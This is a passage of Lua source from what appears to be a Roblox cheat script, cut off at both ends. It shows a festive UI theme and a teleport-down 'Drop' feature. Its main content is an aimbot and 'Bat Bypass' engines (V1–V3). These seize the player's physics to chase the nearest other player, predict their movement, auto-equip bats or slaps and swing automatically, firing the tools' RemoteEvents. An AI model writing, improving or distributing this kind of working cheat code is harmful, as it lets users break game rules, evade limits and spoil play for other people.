		holder.Size=opts.size or UDim2.new(1,-8,0,12)
		holder.ZIndex=opts.z or 17
		holder.Active=false
		local wireY=opts.wireY or 2
		local wire=Instance.new("Frame",holder)
		wire.Name="Wire"
		wire:SetAttribute("XmasLight",true)
		wire.BackgroundColor3=Color3.fromRGB(25,70,30)
		wire.BackgroundTransparency=0.1
		wire.BorderSizePixel=0
		wire.Size=UDim2.new(1,0,0,1)
		wire.Position=UDim2.new(0,0,0,wireY)
		wire.ZIndex=holder.ZIndex
		local n=opts.count or 5
		local bs=opts.bulb or 6
		for i=1,n do
			local frac=(i-0.5)/n
			local b=Instance.new("Frame",holder)
			b.Name="Bulb"
			b:SetAttribute("XmasLight",true)
			b.AnchorPoint=Vector2.new(0.5,0)
			b.Position=UDim2.new(frac,0,0,wireY+(i%2==0 and 2 or 0))
			b.Size=UDim2.fromOffset(bs,math.floor(bs*1.35+0.5))
			b.BorderSizePixel=0
			b.ZIndex=holder.ZIndex+1
			Instance.new("UICorner",b).CornerRadius=UDim.new(1,0)
			local st=Instance.new("UIStroke",b)
			st:SetAttribute("XmasLight",true)
			st.Thickness=1.6
			local cap=Instance.new("Frame",b)
			cap:SetAttribute("XmasLight",true)
			cap.AnchorPoint=Vector2.new(0.5,1)
			cap.Position=UDim2.new(0.5,0,0,1)
			cap.Size=UDim2.new(0.7,0,0,2)
			cap.BackgroundColor3=Color3.fromRGB(45,45,45)
			cap.BorderSizePixel=0
			cap.ZIndex=b.ZIndex+1
			local bulb={f=b,st=st,idx=#bulbs+i}
			paintBulb(bulb,0)
			bulbs[#bulbs+1]=bulb
		end
		holder.Parent=parent
		lightSets[#lightSets+1]=holder
		return holder
	end
	task.spawn(function()
		local step=0
		while true do
			task.wait(0.45)
			if Xmas.on and #bulbs>0 then
				step=step+1
				for i=#bulbs,1,-1 do
					local b=bulbs[i]
					if not b.f.Parent then
						table.remove(bulbs,i)
					else
						pcall(paintBulb,b,step)
					end
				end
			end
		end
	end)
	function Xmas.apply()
		if Xmas.on then
			return
		end
		Xmas.on=true
		if mainEdgeGrad then
			edgeOriginal=mainEdgeGrad.Color
			mainEdgeGrad.Color=ColorSequence.new({
				ColorSequenceKeypoint.new(0,XMAS_RED),
				ColorSequenceKeypoint.new(0.25,Color3.fromRGB(255,255,255)),
				ColorSequenceKeypoint.new(0.5,XMAS_GREEN),
				ColorSequenceKeypoint.new(0.75,XMAS_GOLD),
				ColorSequenceKeypoint.new(1,XMAS_RED),
			})
		end
		-- derecha verde: columna derecha del menu y botones flotantes de la derecha
		pcall(watchRoot,rightCol)
		for _,ref in pairs(UI.stack)do
			if ref.frame and(ref.baseX or 0)>0 then
				pcall(watchRoot,ref.frame)
			end
		end
		-- luces de navidad
		for _,ref in pairs(UI.stack)do
			if ref.frame then
				pcall(makeLights,ref.frame,{count=5,bulb=6,z=17,size=UDim2.new(1,-10,0,12),pos=UDim2.new(0.5,0,0,1),wireY=2})
			end
		end
		if Steal.frame then
			pcall(makeLights,Steal.frame,{count=14,bulb=7,z=60,size=UDim2.new(1,-28,0,14),pos=UDim2.new(0.5,0,0,-4),wireY=2})
		end
		if mainOuter then
			pcall(makeLights,mainOuter,{count=16,bulb=5,z=9,size=UDim2.new(1,-24,0,10),pos=UDim2.new(0.5,0,0,0),wireY=1})
		end
	end
	function Xmas.remove()
		if not Xmas.on then
			return
		end
		Xmas.on=false
		unwatchAll()
		for _,h in ipairs(lightSets)do
			pcall(function()
				h:Destroy()
			end)
		end
		lightSets={}
		bulbs={}
		if mainEdgeGrad and edgeOriginal then
			mainEdgeGrad.Color=edgeOriginal
		end
		edgeOriginal=nil
	end
	if Theme.list[Theme.i]and Theme.list[Theme.i].xmas then
		Xmas.apply()
	end
end
local DROP_ASCEND_DURATION=0.2
local DROP_ASCEND_SPEED=150
Drop.run=function()
	if State.dropEnabled then
		return
	end
	if State.batAimbotToggled then
		State.batAimbotToggled=false
		Aimbot.stop()
		if UI.stack.aimbot then
			UI.stack.aimbot.setOn(false)
		end
	end
	if BatBypass.engineOn and BatBypass.stop then
		BatBypass.stop()
	end
	local char=LP.Character
	if not char then
		return
	end
	local root=char:FindFirstChild("HumanoidRootPart")
	if not root then
		return
	end
	if Conns.dropConnection then
		Conns.dropConnection:Disconnect()
	end
	State.dropEnabled=true
	VelHook.flags.drop=true
	if UI.stack.drop then
		UI.stack.drop.setOn(true)
	end
	local startTime=tick()
	local conn
	conn=RunService.Heartbeat:Connect(function()
		local currentRoot=char and char:FindFirstChild("HumanoidRootPart")
		if not currentRoot then
			conn:Disconnect()
			Conns.dropConnection=nil
			State.dropEnabled=false
			VelHook.flags.drop=nil
			if UI.stack.drop then
				UI.stack.drop.setOn(false)
			end
			return
		end
		if tick()-startTime<DROP_ASCEND_DURATION then
			currentRoot.Velocity=Vector3.new(
				currentRoot.Velocity.X,
				DROP_ASCEND_SPEED,
				currentRoot.Velocity.Z
			)
			return
		end
		conn:Disconnect()
		Conns.dropConnection=nil
		local raycastParams=RaycastParams.new()
		raycastParams.FilterDescendantsInstances={char}
		raycastParams.FilterType=Enum.RaycastFilterType.Exclude
		local hit=workspace:Raycast(currentRoot.Position,Vector3.new(0,-2000,0),raycastParams)
		if hit then
			local humanoid=char:FindFirstChildOfClass("Humanoid")
			currentRoot.CFrame=CFrame.new(
				currentRoot.Position.X,
				hit.Position.Y+((humanoid and humanoid.HipHeight or 2)+currentRoot.Size.Y/2),
				currentRoot.Position.Z
			)
			currentRoot.AssemblyLinearVelocity=Vector3.new(0,0,0)
		end
		State.dropEnabled=false
		VelHook.flags.drop=nil
		if UI.stack.drop then
			UI.stack.drop.setOn(false)
		end
	end)
	Conns.dropConnection=conn
end
local BAT_COUNTER_SLAP_LIST={
	"Bat","Slap","Iron Slap","Gold Slap","Diamond Slap","Emerald Slap","Ruby Slap","Dark Matter Slap",
	"Flame Slap","Nuclear Slap","Galaxy Slap","Glitched Slap",
}
do
	local Pursuit={
		on=false,
		link=nil,
		humanoid=nil,
		savedAutoRotate=nil,
		swinging=false,
		sweptAt=0,
		tracks=setmetatable({},{__mode="k"}),
	}
	local SWING_RANGE=8
	local SWING_COOLDOWN=0.35
	local function guarded(handler)
		return function(...)
			pcall(handler,...)
		end
	end
	function Pursuit.measure(root,now)
		local track=Pursuit.tracks[root]
		if not track then
			track={pos=nil,t=0,vel=Vector3.zero,primed=false}
			Pursuit.tracks[root]=track
		end
		local position=root.Position
		if track.pos then
			local span=now-track.t
			if span>1/240 and span<0.2 then
				local raw=(position-track.pos)/span
				local bounded=Vector3.new(
					math.clamp(raw.X,-150,150),
					math.clamp(raw.Y,-150,150),
					math.clamp(raw.Z,-150,150)
				)
				if track.primed then
					track.vel=track.vel:Lerp(bounded,0.5)
				else
					track.vel=bounded
					track.primed=true
				end
			end
		end
		track.pos,track.t=position,now
		return track.vel
	end
	function Pursuit.trustedVelocity(root,now)
		local reported=root.AssemblyLinearVelocity
		local measured=Pursuit.measure(root,now)
		if measured.Magnitude<0.5 then
			return reported.Magnitude>400 and Vector3.zero or reported
		end
		local gap=(reported-measured).Magnitude
		if reported.Magnitude>250 or gap>math.max(80,measured.Magnitude*1.5)then
			return measured
		end
		return reported
	end
	function Pursuit.forget()
		Pursuit.tracks=setmetatable({},{__mode="k"})
	end
	function Pursuit.sweep(now)
		if now-Pursuit.sweptAt<5 then
			return
		end
		Pursuit.sweptAt=now
		for root in pairs(Pursuit.tracks)do
			if not root.Parent then
				Pursuit.tracks[root]=nil
			end
		end
	end
	function Pursuit.pickTarget(myRoot)
		local bestRoot,bestDistance=nil,math.huge
		for _,player in ipairs(Players:GetPlayers())do
			local character=player~=LP and player.Character
			local root=character and character:FindFirstChild("HumanoidRootPart")
			local humanoid=character and character:FindFirstChildOfClass("Humanoid")
			if root and humanoid and humanoid.Health>0 then
				local distance=(root.Position-myRoot.Position).Magnitude
				if distance<bestDistance then
					bestRoot,bestDistance=root,distance
				end
			end
		end
		return bestRoot,bestDistance
	end
	local function looksMelee(tool)
		local name=tool.Name:lower()
		return name:find("bat")or name:find("slap")
	end
	function Pursuit.findWeapon()
		local character=LP.Character
		if not character then
			return nil
		end
		local humanoid=character:FindFirstChildOfClass("Humanoid")
		local backpack=LP:FindFirstChildOfClass("Backpack")or LP:FindFirstChild("Backpack")
		local function equip(tool)
			if humanoid then
				pcall(function()
					humanoid:EquipTool(tool)
				end)
			end
		end
		for _,name in ipairs(BAT_COUNTER_SLAP_LIST)do
			local tool=character:FindFirstChild(name)
			if tool and tool:IsA("Tool")then
				return tool
			end
		end
		if backpack then
			for _,name in ipairs(BAT_COUNTER_SLAP_LIST)do
				local tool=backpack:FindFirstChild(name)
				if tool and tool:IsA("Tool")then
					equip(tool)
					return tool
				end
			end
		end
		for _,child in ipairs(character:GetChildren())do
			if child:IsA("Tool")and looksMelee(child)then
				return child
			end
		end
		if backpack then
			for _,child in ipairs(backpack:GetChildren())do
				if child:IsA("Tool")and looksMelee(child)then
					equip(child)
					return child
				end
			end
		end
		return nil
	end
	function Pursuit.strike()
		if Pursuit.swinging or not State.autoSwingEnabled then
			return
		end
		Pursuit.swinging=true
		pcall(function()
			local character=LP.Character
			if not character then
				return
			end
			local tool=Pursuit.findWeapon()
			if not tool then
				return
			end
			if tool.Parent~=character then
				local humanoid=character:FindFirstChildOfClass("Humanoid")
				if humanoid then
					pcall(function()
						humanoid:EquipTool(tool)
					end)
				end
			end
			pcall(function()
				tool:Activate()
			end)
		end)
		task.delay(SWING_COOLDOWN,function()
			Pursuit.swinging=false
		end)
	end
	function Pursuit.settle()
		local character=LP.Character
		local root=character and character:FindFirstChild("HumanoidRootPart")
		local current=Pursuit.humanoid
		if not(current and current.Parent)then
			current=character and character:FindFirstChildOfClass("Humanoid")
		end
		if current then
			if Pursuit.savedAutoRotate==nil then
				current.AutoRotate=true
			else
				current.AutoRotate=Pursuit.savedAutoRotate
			end
			current.PlatformStand=false
			pcall(function()
				current:ChangeState(Enum.HumanoidStateType.GettingUp)
			end)
		end
		if root then
			root.AssemblyLinearVelocity=Vector3.new(0,root.AssemblyLinearVelocity.Y*0.3,0)
			root.AssemblyAngularVelocity=Vector3.zero
		end
		Pursuit.humanoid=nil
		Pursuit.savedAutoRotate=nil
	end
	local function chaseSpeed()
		if State.laggerEnabled or State.laggerCarryEnabled then
			return State.aimbotLaggerSpeed
		end
		return State.aimbotSpeed
	end
	local function planVelocity(humanoid,myPos,targetRoot,targetVel)
		local targetPos=targetRoot.Position
		local lead=targetPos+targetVel*0.14+targetRoot.CFrame.LookVector*0.3-myPos
		local flat=Vector3.new(lead.X,0,lead.Z)
		local heading=flat.Magnitude>0 and flat.Unit or Vector3.zero
		local speed=chaseSpeed()
		local vertical=(targetPos.Y+3.7-myPos.Y)*19.5+targetVel.Y*0.8
		if humanoid.FloorMaterial~=Enum.Material.Air then
			vertical=math.max(vertical,13)
		end
		return Vector3.new(heading.X*speed,math.clamp(vertical,-70,110),heading.Z*speed)
	end
	local function faceTarget(root,myPos,targetRoot,targetVel)
		local aim=targetRoot.Position+targetVel*math.clamp(targetVel.Magnitude/150,0.05,0.2)
		if(aim-myPos).Magnitude<=0.1 then
			return
		end
		local wanted=CFrame.lookAt(myPos,aim)
		local rx,ry,rz=(root.CFrame:Inverse()*wanted):ToEulerAnglesXYZ()
		root.AssemblyAngularVelocity=root.CFrame:VectorToWorldSpace(Vector3.new(
			math.clamp(rx,-2.5,2.5)*42,
			math.clamp(ry,-2.5,2.5)*42,
			math.clamp(rz,-2.5,2.5)*42
		))
	end
	function Pursuit.frame()
		if not Pursuit.on then
			return
		end
		local character=LP.Character
		local root=character and character:FindFirstChild("HumanoidRootPart")
		local humanoid=character and character:FindFirstChildOfClass("Humanoid")
		if not root or not humanoid then
			return
		end
		if humanoid~=Pursuit.humanoid then
			Pursuit.humanoid=humanoid
			Pursuit.savedAutoRotate=humanoid.AutoRotate
		end
		humanoid.AutoRotate=false
		if not character:FindFirstChildOfClass("Tool")then
			local weapon=Pursuit.findWeapon()
			if weapon then
				pcall(function()
					humanoid:EquipTool(weapon)
				end)
			end
		end
		local targetRoot,distance=Pursuit.pickTarget(root)
		if not targetRoot then
			return
		end
		local now=os.clock()
		Pursuit.sweep(now)
		local targetVel=Pursuit.trustedVelocity(targetRoot,now)
		local myPos=root.Position
		local desired=planVelocity(humanoid,myPos,targetRoot,targetVel)
		root.AssemblyLinearVelocity=root.AssemblyLinearVelocity:Lerp(desired,0.8)
		local applied=root.AssemblyLinearVelocity
		if math.abs(applied.X)>350 or math.abs(applied.Z)>350 then
			root.AssemblyLinearVelocity=desired
		end
		faceTarget(root,myPos,targetRoot,targetVel)
		if State.autoSwingEnabled and distance<=SWING_RANGE then
			Pursuit.strike()
		end
	end
	local function detach()
		if Pursuit.link then
			pcall(function()
				Pursuit.link:Disconnect()
			end)
			Pursuit.link=nil
		end
	end
	Aimbot.stop=function()
		local wasOn=Pursuit.on
		VelHook.flags.aimbot=nil
		Pursuit.on=false
		detach()
		Pursuit.swinging=false
		Pursuit.forget()
		if wasOn then
			Pursuit.settle()
		end
		State.batAimbotToggled=false
		if UI.stack.aimbot then
			UI.stack.aimbot.setOn(false)
		end
		if BatBypass.refresh then
			pcall(BatBypass.refresh)
		end
	end
	Aimbot.start=function()
		detach()
		if BatBypass.engineOn and BatBypass.stopEngines then
			pcall(BatBypass.stopEngines)
		end
		if State.autoTpDownEnabled then
			State.autoTpDownEnabled=false
			TpDown.stopAuto()
			if UI.toggles.autoTpDown then
				UI.toggles.autoTpDown(false)
			end
		end
		VelHook.flags.aimbot=true
		Pursuit.on=true
		Pursuit.forget()
		local humanoid=LP.Character and LP.Character:FindFirstChildOfClass("Humanoid")
		if humanoid then
			Pursuit.humanoid=humanoid
			Pursuit.savedAutoRotate=humanoid.AutoRotate
			humanoid.AutoRotate=false
		end
		Pursuit.link=RunService.RenderStepped:Connect(guarded(Pursuit.frame))
		State.batAimbotToggled=true
		if UI.stack.aimbot then
			UI.stack.aimbot.setOn(true)
		end
		if BatBypass.refresh then
			pcall(BatBypass.refresh)
		end
	end
end
do
	-- ============================================================
	-- BAT BYPASS  ·  V1 = Aimbot de clean · V2 = Bat Bypass (MVP) · V3 = Bat V3 (MVP)
	-- ============================================================
	local MODES={"V1","V2","V3"}
	local function bypassSpeed(fallback)
		local s=tonumber(State.batBypassSpeed)or fallback
		if s~=s or s<=0 or s==math.huge then
			s=fallback
		end
		return s
	end
	local function isBatName(n)
		n=string.lower(n)
		return string.find(n,"bat",1,true)~=nil or string.find(n,"slap",1,true)~=nil
	end
	local function restoreHumanoid(hum,prevAutoRotate)
		if hum and hum.Parent then
			pcall(function()
				hum.AutoRotate=prevAutoRotate==nil and true or prevAutoRotate
				hum.PlatformStand=false
			end)
		end
	end
	-- -------------------------------------------------- V2: Bat Bypass de MVP
	local V2={enabled=false,conns={},target=nil,nextSwingAt=0,lastClean=0,intended=Vector3.zero,
		track=setmetatable({},{__mode="k"}),prevAutoRotate=nil,prevHumanoid=nil}
	local SAMPLES=6
	function V2.resetTrack()
		V2.intended=Vector3.zero
		V2.nextSwingAt=0
		V2.track=setmetatable({},{__mode="k"})
	end
	function V2.disconnectAll()
		for i=#V2.conns,1,-1 do
			local c=V2.conns[i]
			if c then
				pcall(function()
					c:Disconnect()
				end)
			end
			V2.conns[i]=nil
		end
	end
	function V2.equipBat()
		local char=LP.Character
		if not char then
			return nil
		end
		local hum=char:FindFirstChildOfClass("Humanoid")
		for _,t in ipairs(char:GetChildren())do
			if t:IsA("Tool")and isBatName(t.Name)then
				return t
			end
		end
		local bat=nil
		local bp=LP:FindFirstChildOfClass("Backpack")
		if bp then
			for _,t in ipairs(bp:GetChildren())do
				if t:IsA("Tool")and isBatName(t.Name)then
					bat=t
					break
				end
			end
		end
		if bat and hum then
			pcall(function()
				hum:EquipTool(bat)
			end)
			if bat.Parent~=char then
				pcall(function()
					bat.Parent=char
				end)
			end
		end
		return bat
	end
	function V2.swing(char)
		if not State.autoSwingEnabled then
			return
		end
		char=char or LP.Character
		if not char then
			return
		end
		local held=char:FindFirstChildOfClass("Tool")
		if held then
			local hn=string.lower(held.Name)
			if not(string.find(hn,"bat",1,true)or string.find(hn,"slap",1,true)or string.find(hn,"glove",1,true))then
				return
			end
		end
		local bat=V2.equipBat()
		if bat and bat:IsA("Tool")then
			pcall(function()
				bat:Activate()
			end)
			pcall(function()
				local ev=bat:FindFirstChildWhichIsA("RemoteEvent")
				if ev then
					ev:FireServer()
				end
			end)
		end
	end
	local function validTarget(root)
		if not root or not root.Parent then
			return false
		end
		local hum=root.Parent:FindFirstChildOfClass("Humanoid")
		return hum~=nil and hum.Health>0
	end
	function V2.pickTarget(me)
		local current=V2.target
		local currentDistance=math.huge
		if validTarget(current)then
			currentDistance=(current.Position-me.Position).Magnitude
		else
			current=nil
		end
		local best,bestDistance=nil,math.huge
		for _,plr in ipairs(Players:GetPlayers())do
			if plr~=LP and plr.Character then
				local root=plr.Character:FindFirstChild("HumanoidRootPart")
				if root and validTarget(root)then
					local d=(root.Position-me.Position).Magnitude
					if d<bestDistance then
						bestDistance,best=d,root
					end
				end
			end
		end
		if current and best and best~=current and currentDistance-bestDistance<4 then
			best=current
		end
		V2.target=best
		return best
	end
	function V2.trueVelocity(root,now)
		if not root or not root.Parent then
			return Vector3.zero
		end
		local rec=V2.track[root]
		if not rec then
			rec={s={},vel=Vector3.zero,ready=false}
			V2.track[root]=rec
		end
		local pos=root.Position
		local last=rec.s[#rec.s]
		if last then
			local ddt=now-last.t
			if ddt>1/240 and ddt<0.2 then
				local raw=(pos-last.pos)/ddt
				local cl=Vector3.new(math.clamp(raw.X,-150,150),math.clamp(raw.Y,-150,150),math.clamp(raw.Z,-150,150))
				if rec.ready then
					rec.vel=rec.vel:Lerp(cl,0.5)
				else
					rec.vel=cl
					rec.ready=true
				end
			end
		end
		table.insert(rec.s,{pos=pos,t=now})
		while #rec.s>SAMPLES do
			table.remove(rec.s,1)
		end
		return rec.vel
	end
	function V2.readVelocity(target,now)
		local raw=target.AssemblyLinearVelocity
		local tracked=V2.trueVelocity(target,now)
		if not tracked or tracked.Magnitude<0.5 then
			if raw.Magnitude>400 then
				return Vector3.zero
			end
			return raw
		end
		local diff,rawMag,trackMag=(raw-tracked).Magnitude,raw.Magnitude,tracked.Magnitude
		if rawMag>250 or diff>math.max(80,trackMag*1.5)then
			return tracked
		end
		return raw
	end
	function V2.step(root,hum,target)
		local me,them=root.Position,target.Position
		local spd=bypassSpeed(58)
		local now=os.clock()
		if now-V2.lastClean>=5 then
			V2.lastClean=now
			for tr in pairs(V2.track)do
				if not tr.Parent then
					V2.track[tr]=nil
				end
			end
		end
		local tv=V2.readVelocity(target,now)
		local predictPos=them+tv*0.14+target.CFrame.LookVector*0.3
		local dir=predictPos-me
		local flat=Vector3.new(dir.X,0,dir.Z)
		local flatDir=flat.Magnitude>0.01 and flat.Unit or Vector3.zero
		local yVel=(them.Y+3.7-me.Y)*19.5+tv.Y*0.8
		if hum.FloorMaterial~=Enum.Material.Air then
			yVel=math.max(yVel,13)
		end
		yVel=math.clamp(yVel,-70,110)
		local desired=Vector3.new(flatDir.X*spd,yVel,flatDir.Z*spd)
		root.AssemblyLinearVelocity=root.AssemblyLinearVelocity:Lerp(desired,0.8)
		V2.intended=desired
		local predictTime=math.clamp(tv.Magnitude/150,0.05,0.2)
		local predictedPos=them+tv*predictTime
		if(predictedPos-me).Magnitude>0.1 then
			local rx,ry,rz=(root.CFrame:Inverse()*CFrame.lookAt(me,predictedPos)):ToEulerAnglesXYZ()
			root.AssemblyAngularVelocity=root.CFrame:VectorToWorldSpace(Vector3.new(
				math.clamp(rx,-2.5,2.5)*42,
				math.clamp(ry,-2.5,2.5)*42,
				math.clamp(rz,-2.5,2.5)*42
			))
		end
		local vel=root.AssemblyLinearVelocity
		if math.abs(vel.X)>350 or math.abs(vel.Z)>350 then
			root.AssemblyLinearVelocity=V2.intended
		end
		return(root.Position-them).Magnitude<=8
	end
	function V2.loop()
		if not V2.enabled then
			return
		end
		local char=LP.Character
		local root=char and char:FindFirstChild("HumanoidRootPart")
		local hum=char and char:FindFirstChildOfClass("Humanoid")
		if not root or not hum or hum.Health<=0 then
			return
		end
		if not char:FindFirstChildOfClass("Tool")then
			pcall(V2.equipBat)
		end
		local target=V2.pickTarget(root)
		if not target then
			hum.AutoRotate=true
			root.AssemblyAngularVelocity=Vector3.zero
			V2.resetTrack()
			return
		end
		hum.AutoRotate=false
		local inRange=V2.step(root,hum,target)
		if inRange and State.autoSwingEnabled and os.clock()>=V2.nextSwingAt then
			V2.nextSwingAt=os.clock()+0.08
			pcall(V2.swing,char)
		end
	end
	function V2.stop()
		if not V2.enabled and #V2.conns==0 then
			return
		end
		V2.enabled=false
		V2.disconnectAll()
		V2.target=nil
		V2.resetTrack()
		local char=LP.Character
		local hum=char and char:FindFirstChildOfClass("Humanoid")
		local root=char and char:FindFirstChild("HumanoidRootPart")
		if V2.prevHumanoid and V2.prevHumanoid.Parent then
			restoreHumanoid(V2.prevHumanoid,V2.prevAutoRotate)
		elseif hum then
			restoreHumanoid(hum,true)
		end
		if root then
			pcall(function()
				root.AssemblyAngularVelocity=Vector3.zero
			end)
		end
		V2.prevHumanoid=nil
		V2.prevAutoRotate=nil
	end
	function V2.start()
		if V2.enabled then
			return true
		end
		local char=LP.Character
		local hum=char and char:FindFirstChildOfClass("Humanoid")
		local root=char and char:FindFirstChild("HumanoidRootPart")
		if not hum or not root or hum.Health<=0 then
			return false
		end
		V2.disconnectAll()
		V2.enabled=true
		V2.prevHumanoid=hum
		V2.prevAutoRotate=hum.AutoRotate
		V2.target=nil
		V2.resetTrack()
		pcall(V2.equipBat)
		table.insert(V2.conns,RunService.RenderStepped:Connect(function()
			pcall(V2.loop)
		end))
		table.insert(V2.conns,LP.CharacterAdded:Connect(function()
			task.wait(0.35)
			if not V2.enabled then
				return
			end
			V2.target=nil
			V2.resetTrack()
			local nc=LP.Character
			local nh=nc and nc:FindFirstChildOfClass("Humanoid")
			if nh then
				V2.prevHumanoid=nh
			end
			pcall(V2.equipBat)
		end))
		return true
	end
	-- -------------------------------------------------- V3: Bat V3 de MVP (Vision Hub)
	local V3={
		enabled=false,conn=nil,
		pred=setmetatable({},{__mode="k"}),
		prevAutoRotate=nil,prevHumanoid=nil,
		cfg={
			VERT_SPEED=52,
			DIST=-2.8,
			HEIGHT=4.75,
			V_OFF=1,
			TURN_SPEED=285,
			MAX_TURN_RATE=28,
			MAX_PREDICTION_SPEED=80,
			MAX_LEAD=0.12,
			VELOCITY_SMOOTHING=0.25,
			HORIZ_SPEED=58,
		},
	}
	function V3.reset()
		V3.pred=setmetatable({},{__mode="k"})
	end
	function V3.findBat()
		local char=LP.Character
		if not char then
			return nil
		end
		local equipped=char:FindFirstChildOfClass("Tool")
		if equipped and isBatName(equipped.Name)then
			return equipped
		end
		local bp=LP:FindFirstChildOfClass("Backpack")
		if bp then
			for _,tool in ipairs(bp:GetChildren())do
				if tool:IsA("Tool")and isBatName(tool.Name)then
					return tool
				end
			end
		end
		return nil
	end
	function V3.nearest(myRoot)
		local best,bestDist=nil,math.huge
		for _,player in ipairs(Players:GetPlayers())do
			if player~=LP and player.Character then
				local tr=player.Character:FindFirstChild("HumanoidRootPart")
				local th=player.Character:FindFirstChildOfClass("Humanoid")
				if tr and th and th.Health>0 then
					local d=(tr.Position-myRoot.Position).Magnitude
					if d<bestDist then
						bestDist=d
						best=tr
					end
				end
			end
		end
		return best
	end
	function V3.predictVelocity(target)
		if not target then
			return Vector3.zero
		end
		local cfg=V3.cfg
		local now=tick()
		local d=V3.pred[target]
		if not d then
			V3.pred[target]={pos=target.Position,time=now,vel=Vector3.zero}
			return Vector3.zero
		end
		local vel=(target.Position-d.pos)/math.clamp(now-d.time,1/120,0.25)
		if vel.Magnitude>cfg.MAX_PREDICTION_SPEED then
			vel=vel.Unit*cfg.MAX_PREDICTION_SPEED
		end
		d.vel=d.vel:Lerp(vel,cfg.VELOCITY_SMOOTHING)
		d.pos=target.Position
		d.time=now
		return d.vel
	end
	function V3.loop()
		if not V3.enabled then
			return
		end
		local cfg=V3.cfg
		local char=LP.Character
		local hum=char and char:FindFirstChildOfClass("Humanoid")
		local root=char and char:FindFirstChild("HumanoidRootPart")
		if not root or not hum or hum.Health<=0 then
			return
		end
		local horizSpeed=bypassSpeed(cfg.HORIZ_SPEED)
		if not char:FindFirstChildOfClass("Tool")then
			local bat=V3.findBat()
			if bat then
				pcall(function()
					hum:EquipTool(bat)
				end)
			end
		end
		local target=V3.nearest(root)
		if not target then
			hum.AutoRotate=true
			root.AssemblyAngularVelocity=Vector3.zero
			return
		end
		hum.AutoRotate=false
		local vel=V3.predictVelocity(target)
		local aim=target.Position
			+vel*math.clamp(vel.Magnitude/130,0.05,cfg.MAX_LEAD)
			+Vector3.new(0,cfg.V_OFF,0)
		local delta=aim-root.Position
		local flat=Vector3.new(delta.X,0,delta.Z)
		if delta.Magnitude>0.01 and flat.Magnitude>0.01 then
			local yaw=root.Orientation.Y
			local yawDiff=(math.deg(math.atan2(-flat.X,-flat.Z))-yaw+180)%360-180
			local pitch=root.Orientation.X
			local pitchDiff=(math.deg(math.atan2(delta.Y,flat.Magnitude))-pitch+180)%360-180
			local turnY=math.clamp(math.rad(yawDiff)*cfg.TURN_SPEED,-cfg.MAX_TURN_RATE,cfg.MAX_TURN_RATE)
			local turnX=math.clamp(math.rad(pitchDiff)*cfg.TURN_SPEED,-cfg.MAX_TURN_RATE,cfg.MAX_TURN_RATE)
			local yawRad=math.rad(root.Orientation.Y)
			local sideDir=Vector3.new(math.cos(yawRad),0,-math.sin(yawRad))
			root.AssemblyAngularVelocity=Vector3.new(0,turnY,0)+sideDir*turnX
		else
			root.AssemblyAngularVelocity=Vector3.zero
		end
		local unit=delta.Magnitude>0.01 and delta.Unit or Vector3.zero
		local offset=aim-unit*cfg.DIST+Vector3.new(0,cfg.HEIGHT,0)-root.Position
		local offFlat=Vector3.new(offset.X,0,offset.Z)
		local horiz=offFlat.Magnitude>0.1 and offFlat.Unit*horizSpeed or Vector3.zero
		local vert
		if math.abs(offset.Y)>0.1 then
			vert=Vector3.new(0,math.sign(offset.Y)*cfg.VERT_SPEED,0)
		else
			vert=Vector3.new(0,-2,0)
		end
		root.AssemblyLinearVelocity=horiz+vert
		if offFlat.Magnitude>0.5 then
			pcall(function()
				hum:Move(offFlat.Unit,false)
			end)
		end
		if State.autoSwingEnabled then
			local tool=char:FindFirstChildOfClass("Tool")
			if tool then
				pcall(function()
					tool:Activate()
				end)
			end
		end
	end
	function V3.start()
		if V3.enabled then
			return true
		end
		V3.enabled=true
		local char=LP.Character
		local hum=char and char:FindFirstChildOfClass("Humanoid")
		if hum then
			V3.prevHumanoid=hum
			V3.prevAutoRotate=hum.AutoRotate
		end
		V3.reset()
		V3.conn=RunService.RenderStepped:Connect(function()
			pcall(V3.loop)
		end)
		return true
	end
	function V3.stop()
		if not V3.enabled then
			return
		end
		V3.enabled=false
		if V3.conn then
			V3.conn:Disconnect()
			V3.conn=nil
		end
		local char=LP.Character
		if char then
			local root=char:FindFirstChild("HumanoidRootPart")
			local hum=char:FindFirstChildOfClass("Humanoid")
			if root then
				root.AssemblyLinearVelocity=Vector3.zero
				root.AssemblyAngularVelocity=Vector3.zero
			end
			if hum then
				hum.AutoRotate=true
				hum.PlatformStand=false
				hum.Sit=false
				pcall(function()
					hum:ChangeState(Enum.HumanoidStateType.GettingUp)
				end)
				task.defer(function()
					if not hum.Parent or hum.Health<=0 then
						return
					end
					local inAir=hum.FloorMaterial==Enum.Material.Air
					pcall(function()
						hum:ChangeState(inAir and Enum.HumanoidStateType.Freefall or Enum.HumanoidStateType.Running)
					end)
				end)
			end
		end
		V3.prevHumanoid=nil
		V3.prevAutoRotate=nil
		V3.reset()
	end
	-- -------------------------------------------------- control general
	local engines={V2=V2,V3=V3}
	function BatBypass.isOn()
		if BatBypass.mode=="V1"then
			return State.batAimbotToggled==true
		end
		return BatBypass.engineOn==true
	end
	function BatBypass.refresh()
		local on=BatBypass.isOn()
		local ref=UI.stack.batBypass
		if ref then
			if ref.isOn()~=on then
				ref.setOn(on)
			elseif UI.menuToggles.batBypass then
				UI.menuToggles.batBypass(on)
			end
			if ref.setModeText then
				ref.setModeText(BatBypass.mode)
			end
		elseif UI.menuToggles.batBypass then
			UI.menuToggles.batBypass(on)
		end
		if UI.setBatBypassMode then
			UI.setBatBypassMode(BatBypass.mode)
		end
	end
	local function stopEngines()
		local was=BatBypass.engineOn
		BatBypass.engineOn=false
		State.batBypassEnabled=false
		VelHook.flags.batBypass=nil
		pcall(V2.stop)
		pcall(V3.stop)
		return was
	end
	local function clearConflicts()
		if State.autoLeftEnabled then
			State.autoLeftEnabled=false
			AutoPlay.stopLeft()
			if UI.stack.autoLeft then
				UI.stack.autoLeft.setOn(false)
			end
		end
		if State.autoRightEnabled then
			State.autoRightEnabled=false
			AutoPlay.stopRight()
			if UI.stack.autoRight then
				UI.stack.autoRight.setOn(false)
			end
		end
		if State.autoTpDownEnabled then
			State.autoTpDownEnabled=false
			TpDown.stopAuto()
			if UI.toggles.autoTpDown then
				UI.toggles.autoTpDown(false)
			end
		end
	end
	function BatBypass.start()
		clearConflicts()
		if BatBypass.mode=="V1"then
			stopEngines()
			pcall(Aimbot.start)
			BatBypass.refresh()
			Config.request()
			return State.batAimbotToggled==true
		end
		if State.batAimbotToggled then
			pcall(Aimbot.stop)
		end
		stopEngines()
		local engine=engines[BatBypass.mode]
		local ok,started=pcall(engine.start)
		if ok and started~=false then
			BatBypass.engineOn=true
			State.batBypassEnabled=true
			VelHook.flags.batBypass=true
		end
